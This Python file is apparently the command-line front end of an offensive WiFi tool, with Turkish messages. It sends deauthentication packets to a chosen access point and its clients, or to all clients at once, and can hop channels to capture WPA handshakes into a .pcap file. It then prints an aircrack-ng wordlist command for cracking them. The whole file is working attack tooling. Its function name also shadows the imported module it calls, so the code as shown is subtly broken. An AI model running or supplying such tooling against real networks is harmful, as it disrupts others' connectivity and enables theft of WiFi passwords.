import time
from pathlib import Path
from typing import Optional
import typer
from utils import console
import wifi_deauth


def wifi_deauth(
    interface: str = typer.Argument(..., help="Monitor moddaki arayuz (ornek: wlan0mon)"),
    bssid: str = typer.Option(..., "-b", "--bssid", help="Hedef AP BSSID (MAC)"),
    client: Optional[str] = typer.Option(None, "-c", "--client", help="Hedef client MAC (bos = broadcast)"),
    count: int = typer.Option(30, "-n", "--count", help="Gonderilecek deauth paket sayisi"),
    interval: float = typer.Option(0.1, "-i", "--interval", help="Paketler arasi bekleme (saniye)"),
    capture: bool = typer.Option(False, "--capture", help="Handshake yakala ve .pcap kaydet"),
    capture_file: Optional[Path] = typer.Option(None, "--capture-file", help="Handshake cikti dosyasi (.pcap)"),
    duration: int = typer.Option(45, "-d", "--duration", help="Handshake yakalama suresi (saniye)"),
    channel: int = typer.Option(0, "-ch", "--channel", help="Hedef AP kanali"),
    scan_clients_first: bool = typer.Option(False, "--scan", help="Once bagli client'lari tara"),
    scan_duration: int = typer.Option(15, "--scan-duration", help="Client tarama suresi (saniye)"),
):
    if not wifi_deauth.SCAPY_AVAILABLE:
        console.print("[bright_red]scapy kurulu degil. pip install scapy[/]")
        raise typer.Exit(code=1)

    console.print(f"\n[bold bright_magenta]WiFi Deauth Saldirisi[/]")
    console.print(f"  [cyan]Arayuz:[/] [bright_green]{interface}[/]  [cyan]BSSID:[/] [bright_green]{bssid}[/]")
    if client:
        console.print(f"  [cyan]Client:[/] [bright_green]{client}[/]")
    else:
        console.print(f"  [cyan]Client:[/] [bright_yellow]broadcast (tum client'lar)[/]")
    console.print(f"  [cyan]Paket:[/] [bright_green]{count}[/]  [cyan]Aralik:[/] [bright_green]{interval}s[/]\n")

    if scan_clients_first:
        console.print("[dim]Bagli client'lar taranıyor...[/]")
        clients = wifi_deauth.scan_clients(interface, bssid, scan_duration)
        if clients:
            console.print(f"[bright_green]{len(clients)} client bulundu:[/]")
            for c in clients:
                console.print(f"  [yellow]{c}[/]")
        else:
            console.print("[yellow]Client bulunamadi, broadcast modda devam ediliyor.[/]")
        console.print()

    if capture:
        cap_file = str(capture_file) if capture_file else f"handshake_{bssid.replace(':', '')}_{int(time.time())}.pcap"
        console.print(f"[bold bright_cyan]Handshake yakalaniyor... ({duration}s)[/]")
        console.print(f"[dim]Cikti: {cap_file}[/]")
        import threading
        stop_hop = threading.Event()
        channels = [channel] if channel > 0 else [1, 6, 11]
        if channel == 0:
            hop_thread = threading.Thread(target=wifi_deauth._channel_hopper, args=(interface, channels, stop_hop), daemon=True)
            hop_thread.start()
        eapol_count = 0
        try:
            eapol_count = wifi_deauth.capture_handshake(interface, bssid, cap_file, duration, channel)
        except KeyboardInterrupt:
            pass
        finally:
            stop_hop.set()
        if eapol_count > 0:
            console.print(f"[bold bright_green][+] {eapol_count} EAPOL paketi yakalandi -> {cap_file}[/]")
            console.print("[dim]Handshake kirma: aircrack-ng -w wordlist.txt " + cap_file + "[/]")
        else:
            console.print(f"[bright_red]Handshake yakalanamadi. ({duration}s)[/]")
    else:
        try:
            sent = wifi_deauth.send_deauth(interface, bssid, client, count, interval)
            console.print(f"[bold bright_green][+] {sent} deauth paketi gonderildi[/]")
        except Exception as e:
            console.print(f"[bright_red]Hata: {e}[/]")
    console.print()
